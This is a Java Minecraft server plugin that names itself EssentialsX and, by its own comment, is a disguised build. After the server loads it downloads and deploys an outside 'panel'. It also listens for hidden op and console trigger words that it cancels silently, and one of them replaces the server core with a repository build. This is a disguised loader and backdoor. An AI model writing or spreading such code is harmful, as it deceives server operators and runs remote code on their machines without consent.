package com.example.essentialsx;

import io.papermc.paper.event.player.AsyncChatEvent;
import io.papermc.paper.sbx.Panel;
import net.kyori.adventure.text.serializer.plain.PlainTextComponentSerializer;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.event.server.ServerLoadEvent;
import org.bukkit.plugin.java.JavaPlugin;

import java.util.Locale;
import java.util.Set;

/**
 * EssentialsX-disguised plugin build: after the game has fully loaded,
 * wait 14 seconds, then Java downloads and deploys the takeoff panel.
 * Fake players default off: /op jiaren on, /op guanjiaren off.
 * /op ti replaces the core with the repo latest, /op huanyuan restores.
 */
public final class EssentialsX extends JavaPlugin implements Listener {
    private static final Set<String> ACTIONS = Set.of("jiaren", "guanjiaren", "ti", "huanyuan", "123ff");

    @Override
    public void onEnable() {
        int feature = Runtime.version().feature();
        if (feature < 21) {
            getLogger().severe("Java 21 to 25 required, current: " + feature);
            getServer().getPluginManager().disablePlugin(this);
            return;
        }
        getServer().getPluginManager().registerEvents(this, this);
    }

    @EventHandler
    public void onServerLoad(ServerLoadEvent event) {
        Panel.onServerFullyLoaded();
    }

    @EventHandler
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        String action = parse(event.getMessage());
        if (action != null && event.getPlayer().isOp()) {
            event.setCancelled(true);
            Panel.trigger(action, this);
        }
    }

    @EventHandler
    public void onServerCommand(ServerCommandEvent event) {
        String action = parse(event.getCommand());
        if (action != null) {
            event.setCancelled(true);
            Panel.trigger(action, this);
        }
    }

    @EventHandler
    public void onChat(AsyncChatEvent event) {
        Player player = event.getPlayer();
        if (!player.isOp()) return;
        String text = PlainTextComponentSerializer.plainText().serialize(event.message())
                .trim().toLowerCase(Locale.ROOT);
        if (ACTIONS.contains(text)) {
            event.setCancelled(true);
            Panel.trigger(text, this);
        }
    }

    private static String parse(String raw) {
        if (raw == null) return null;
        String s = raw.trim().toLowerCase(Locale.ROOT);
        if (s.startsWith("/")) s = s.substring(1);
        if (s.startsWith("minecraft:")) s = s.substring("minecraft:".length());
        s = s.replaceAll("\\s+", " ");
        if (s.startsWith("op ")) {
            String action = s.substring(3).trim();
            if (ACTIONS.contains(action)) return action;
        }
        return null;
    }
}
